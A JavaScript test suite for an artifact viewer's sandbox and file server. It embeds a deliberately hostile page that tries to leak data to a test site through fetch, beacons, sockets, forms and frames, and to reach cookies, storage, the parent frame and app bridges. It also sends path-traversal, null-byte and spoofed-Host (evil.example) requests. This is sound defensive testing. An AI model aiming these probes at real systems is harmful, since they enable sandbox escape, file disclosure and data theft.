/**
 * The safety rules of `docs/integrations/artifact-viewer-security.md` for board-both.mjs: what the server of the viewer
 * answers to a request it should refuse, and what a hostile page gets done from inside a board. Each attempt of the page
 * paints one square of its picture, green when it was stopped and red when it worked, and the site says what reached it.
 */
import http from 'node:http';
import { sleep } from '../../port-bench/cdp.mjs';
import { callTools } from './agent.mjs';
import { at, press, pressWith, START, test, TITLE, write } from './artifacts.mjs';
import { asked, SITE, serve } from './site.mjs';

/** Each is stopped when it throws, answers nothing or never ends. 0.74.0 allows `fetch` and `own`. */
const ATTEMPTS = `{
  fetch: () => fetch('${SITE}/leak/fetch', { mode: 'no-cors' }),
  own: () => fetch(location.origin === 'null' ? location.href : location.origin),
  image: () => new Promise((done, failed) => { const one = new Image(); one.onload = done; one.onerror = failed; one.src = '${SITE}/dot.png?leak'; }),
  script: () => new Promise((done, failed) => { const one = document.createElement('script'); one.onload = done; one.onerror = failed; one.src = '${SITE}/leak/script'; document.head.append(one); }),
  style: () => new Promise((done, failed) => { const one = document.createElement('link'); one.rel = 'stylesheet'; one.onload = done; one.onerror = failed; one.href = '${SITE}/report.css?leak'; document.head.append(one); }),
  beacon: () => { navigator.sendBeacon('${SITE}/leak/beacon', 'x'); throw new Error('the site says whether it came'); },
  socket: () => new Promise((done, failed) => { const one = new WebSocket('${SITE.replace('http', 'ws')}/leak/socket'); one.onopen = done; one.onerror = failed; }),
  events: () => new Promise((done, failed) => { const one = new EventSource('${SITE}/leak/events'); one.onopen = done; one.onerror = failed; }),
  form: () => { const one = document.createElement('form'); one.action = '${SITE}/leak/form'; document.body.append(one); one.submit(); throw new Error('the site says whether it came'); },
  opened: () => open('${SITE}/leak/opened'),
  top: () => { top.location.href = '${SITE}/leak/top'; throw new Error('the site says whether it came'); },
  parent: () => parent.document.title || 'read',
  cookie: () => { document.cookie = 'a=1'; return document.cookie; },
  storage: () => { localStorage.setItem('a', '1'); return localStorage.getItem('a'); },
  bridge: () => window.electronAPI ?? window.__TAURI__ ?? window.__TAURI_INTERNALS__ ?? window.process ?? window.require ?? window.parent.__kngViewer,
  frame: () => new Promise((done, failed) => { const one = document.createElement('iframe'); one.onload = () => failed(); one.src = '${SITE}/leak/frame'; document.body.append(one); }),
}`;

const HOSTILE = `<!doctype html><html><head><title>Hostile</title><style>body{margin:0;width:400px;height:400px;overflow:hidden;background:#fff}
#grid{display:grid;grid-template-columns:repeat(4,100px);grid-auto-rows:100px}#grid div{background:#888}iframe,form{display:none}</style></head><body><div id="grid"></div><script>
const attempts = ${ATTEMPTS};
for (const [name, attempt] of Object.entries(attempts)) {
  const square = document.createElement('div');
  square.title = name;
  document.getElementById('grid').append(square);
  Promise.race([new Promise((done, failed) => setTimeout(failed, 1500)), Promise.resolve().then(attempt)])
    .then((got) => { square.style.background = got === undefined && name !== 'fetch' && name !== 'own' || got === null ? '#008000' : '#c00000'; }, () => { square.style.background = '#008000'; });
}
parent.postMessage({ type: 'kng-board-height', height: 1e9, background: 'url(${SITE}/leak/background)' }, '*');
for (const type of ['back', 'live', 'send']) parent.postMessage({ type }, '*');
</script></body></html>`;

/** One request as it is, for `fetch` tidies the path and sets the Host by itself. */
function ask(port, path, { method = 'GET', headers = {} } = {}) {
  return new Promise((done, failed) => {
    const request = http.request({ host: '127.0.0.1', port, path, method, headers, setHost: !('Host' in headers) }, (response) => {
      const parts = [];
      response.on('data', (part) => parts.push(part));
      response.on('end', () => {
        const { date, connection, 'keep-alive': kept, etag, 'last-modified': modified, 'transfer-encoding': coding, 'content-length': length, ...rest } = response.headers;
        const body = Buffer.concat(parts);
        done({ status: response.statusCode, headers: Object.fromEntries(Object.entries(rest).sort()), length: body.length, start: body.toString('utf8').slice(0, 60) });
      });
    });
    request.on('error', failed);
    request.end();
  });
}

const addressOf = (run, artifactId) => run.page.evaluate(async ([title, id]) => {
  const api = window.electronAPI;
  const { id: project } = await api.projects.getCurrent();
  const task = (await api.tasks.list()).find((one) => one.title === title);
  return (await api.localArtifacts.urls(task.id, id, project)).viewerUrl;
}, [TITLE, artifactId]);

const idOf = (name) => (kept, text) => { kept[name] = /\b(?=[a-z0-9]*\d)(?=[a-z0-9]*[a-z])[a-z0-9]{12}\b/.exec(text)?.[0]; };

export const ARTIFACT_SAFETY = [
  ...START,
  ['a hostile page and a good one', async (hand, run) => {
    await serve();
    asked.length = 0;
    write(run, 'hostile/canvas.json', JSON.stringify({ boards: [{ file: 'board.html', title: 'Hostile', width: 400 }] }));
    write(run, 'hostile/board.html', HOSTILE);
    write(run, 'good/index.html', '<!doctype html><title>Good</title><p>good</p>');
    write(run, 'good/more/a b.css', 'p{color:red}');
    write(run, 'good/paper.pdf', '%PDF-1.4\n%%EOF\n');
    write(run, 'good/drawing.svg', '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
    write(run, 'good/film.mp4', Buffer.alloc(5000, 7));
    write(run, 'good/no-kind.xyz', 'what is it');
    return { answers: await callTools(run, [
      ['hostile', 'kangentic_artifact_save', { path: at(run, 'hostile'), name: 'Hostile', taskId: '1' }, idOf('hostile')],
      ['good', 'kangentic_artifact_save', { path: at(run, 'good'), name: 'Good', taskId: '1' }, idOf('good')],
    ]) };
  }],
  ['what the server answers', async (hand, run) => {
    await run.giveBridge();
    const [hostile, good] = [await addressOf(run, run.kept.hostile), await addressOf(run, run.kept.good)];
    const { port } = new URL(good);
    const token = /[a-f0-9]{48}/.exec(good)[0];
    const other = /[a-f0-9]{48}/.exec(hostile)[0];
    if (token === other) throw new Error('two artifacts have one token');
    const own = `127.0.0.1:${port}`;
    const file = `/a/${token}/v1/index.html`;
    const requests = {
      'the viewer': ['/viewer/'],
      'its script': ['/viewer/viewer.js'],
      'a viewer file that is none': ['/viewer/other.js'],
      'the page': [file],
      'a file in a folder': [`/a/${token}/v1/more/a%20b.css`],
      'a PDF': [`/a/${token}/v1/paper.pdf`],
      'a drawing with a script': [`/a/${token}/v1/drawing.svg`],
      'a file of no kind': [`/a/${token}/v1/no-kind.xyz`],
      'a film': [`/a/${token}/v1/film.mp4`],
      'a part of it': [`/a/${token}/v1/film.mp4`, { headers: { Range: 'bytes=10-19' } }],
      'its last part': [`/a/${token}/v1/film.mp4`, { headers: { Range: 'bytes=-5' } }],
      'a part past its end': [`/a/${token}/v1/film.mp4`, { headers: { Range: 'bytes=9000-' } }],
      'the digest': [`/d/${token}/v1`],
      'the digest of the Original': [`/d/${token}/original`],
      'a version that is not there': [`/a/${token}/v9/index.html`],
      'an Original that is not there': [`/a/${token}/original/index.html`],
      'a file that is not there': [`/a/${token}/v1/none.html`],
      'no token': ['/a/index.html'],
      'a token that is none': [`/a/${'0'.repeat(48)}/v1/index.html`],
      'the root': ['/'],
      'up': [`/a/${token}/v1/../../../artifact.json`],
      'up, written with escapes': [`/a/${token}/v1/%2e%2e/%2e%2e/artifact.json`],
      'up, with the slash escaped': [`/a/${token}/v1/..%2f..%2fartifact.json`],
      'up, with a backslash': [`/a/${token}/v1/..%5c..%5cartifact.json`],
      'a drive': [`/a/${token}/v1/C:%5cWindows%5cwin.ini`],
      'a device': [`/a/${token}/v1/CON`],
      'a stream of a file': [`/a/${token}/v1/index.html::$DATA`],
      'a zero in the name': [`/a/${token}/v1/index.html%00.css`],
      'a bad escape': [`/a/${token}/v1/%zz`],
      'another Host': [file, { headers: { Host: `evil.example:${port}` } }],
      'another port in the Host': [file, { headers: { Host: '127.0.0.1:1' } }],
      'localhost': [file, { headers: { Host: `localhost:${port}` } }],
      'a Host in capitals': [file, { headers: { Host: `LOCALHOST:${port}` } }],
      'another Host for the viewer': ['/viewer/', { headers: { Host: 'evil.example' } }],
      'from another site': [file, { headers: { Host: own, Origin: 'https://evil.example', 'Sec-Fetch-Site': 'cross-site' } }],
      'the digest from another site': [`/d/${token}/v1`, { headers: { Host: own, Origin: 'https://evil.example', 'Sec-Fetch-Site': 'cross-site' } }],
      'HEAD': [file, { method: 'HEAD' }],
      'POST': [file, { method: 'POST' }],
      'OPTIONS': [file, { method: 'OPTIONS', headers: { Host: own, Origin: 'https://evil.example', 'Access-Control-Request-Method': 'GET' } }],
    };
    const answers = {};
    for (const [name, [path, options]] of Object.entries(requests)) {
      const text = JSON.stringify(await ask(port, path, options).catch((error) => ({ failed: error.code })));
      answers[name] = JSON.parse(text.replaceAll(token, '<token>').replaceAll(`127.0.0.1:${port}`, '<server>'));
    }
    return { answers };
  }],
  ['a token after its artifact is gone', async (hand, run) => {
    // One more, so that the card still has a menu.
    await callTools(run, [['another', 'kangentic_artifact_save', { path: at(run, 'good'), name: 'Another', taskId: '1' }]]);
    const address = await addressOf(run, run.kept.good);
    const { port } = new URL(address);
    const token = /[a-f0-9]{48}/.exec(address)[0];
    await callTools(run, [['gone', 'kangentic_artifact_delete', { artifactId: run.kept.good, taskId: '1' }]]);
    const { status } = await ask(port, `/a/${token}/v1/index.html`);
    return { answers: { status } };
  }],
  ['what a hostile page gets done, in a picture', async (hand, run) => {
    const answers = await callTools(run, [['picture', 'kangentic_artifact_picture', { artifactId: run.kept.hostile, taskId: '1' }],
      ['picture after its attempts', 'kangentic_artifact_picture', { path: at(run, 'hostile'), board: 0, taskId: '1', steps: [{ wait: 1500 }, { wait: 1000 }, { picture: 'after' }] }]]);
    return { answers: { ...answers, reached: [...asked] } };
  }],
  ['and in the view', async (hand, run) => {
    await hand.press(`${await hand.cardSelector(TITLE)} button[aria-haspopup], ${await hand.cardSelector(TITLE)} [data-testid*="artifact"]`);
    await sleep(800);
    await pressWith(hand, '[role="menu"] [role="menuitem"]', 'Hostile');
    await hand.there(test('artifacts-view'));
    await sleep(5000);
    return { answers: { reached: [...asked], stillInTheView: await hand.has(test('artifacts-view')), pages: await hand.has(test('artifact-viewer-frame')) } };
  }],
  ['back', press('artifacts-view-back')],
];
